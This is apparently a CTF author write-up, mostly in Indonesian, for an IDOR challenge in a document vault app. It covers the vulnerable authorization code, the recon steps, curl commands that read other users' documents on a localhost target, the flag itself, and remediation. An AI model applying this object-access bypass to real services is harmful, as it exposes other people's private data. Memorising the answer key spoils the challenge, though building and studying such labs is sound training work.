# AUTHOR_WRITEUP — Broken Vault (Challenge 12)

## 1. Challenge Overview

Aplikasi vault dokumen. Login (`guest/guest123`, `alice/alice123`) memberi cookie `uid`.
Dokumen diakses via nested route `/users/<uid>/documents/<doc_id>`.
Flag ada di doc 103 milik vaultkeeper (user 3, tanpa credentials yang diberikan).

## 2. Intended Vulnerability

IDOR / broken object-level authorization: path `uid` dicek terhadap session,
tapi `doc_id` tidak pernah dicek kepemilikannya.

## 3. Vulnerable Code

`src/app.py:get_doc`:

```python
if uid != me:
    return ... "Forbidden" ..., 403
# doc ownership NEVER checked — doc_id is authoritative
body = DOCS[doc_id]  # any doc readable as long as uid == me
```

## 4. Why it is Vulnerable

Developer mengira nested route `/users/{uid}/...` sudah cukup sebagai authorization
("user hanya bisa membuka path miliknya"). Padahal `uid` di path hanya cosmetic;
otorisasi yang benar harus memeriksa `DOCS[doc_id].owner_id == me`.
Akibatnya `/users/1/documents/103` (jalur milik guest, dokumen milik vaultkeeper) lolos.

## 5. Recon

1. `GET /` → login form, hint `guest / guest123`.
2. `POST /login guest/guest123` → cookie `uid=1`, dashboard list `/users/1/documents/101`.
3. Halaman menyebut `alice (id 2), vaultkeeper (id 3)` + pola URL `/users/<uid>/documents/<doc_id>`.
4. `GET /users/3/documents/103` (cookie guest) → 403 `not your user path` (path uid dicek).
5. `GET /users/1/documents/102` → 200 dokumen alice (doc_id TIDAK dicek) → IDOR terkonfirmasi.

## 6. Intended Exploitation

```bash
# login, simpan cookie
curl -c jar -s -d "username=guest&password=guest123" http://localhost:8012/login -o /dev/null
# dokumen sendiri
curl -b jar -s http://localhost:8012/users/1/documents/101 | grep -o "shopping list"
# dokumen alice via jalur sendiri
curl -b jar -s http://localhost:8012/users/1/documents/102 | grep -o "project notes"
# memo vaultkeeper → flag
curl -b jar -s http://localhost:8012/users/1/documents/103 | grep -o "OWL{[^}]*}"
# → OWL{v4ult_p4th_c0nfus10n_1d0r_pwn3d_12b8e4}
```

## 7. Flag Location

`/app/flag.txt` di container, di-embed ke body doc 103. Flag: `OWL{v4ult_p4th_c0nfus10n_1d0r_pwn3d_12b8e4}`.
Tidak ada di homepage / login / dokumen guest.

## 8. Expected Result

Peserta membedakan peran `uid` vs `doc_id` → bypass dengan mempertahankan uid miliknya sambil menaikkan doc_id → flag.

## 9. Difficulty Reasoning

Medium+: bukan `?id=2` langsung (itu challenge 05). Butuh memahami relasi dua identifier
dan menemukan bahwa hanya satu yang diotorisasi. 403 yang menyesatkan pada `/users/3/...`
memaksa reasoning tambahan.

## 10. Remediation

- Otorisasi berbasis object: `if DOCS[doc_id].owner_id != me: 403`.
- Jangan percaya path parameter sebagai bukti kepemilikan; cek di server per-object.
- Gunakan random unguessable ID + tetap cek ownership (defense in depth).
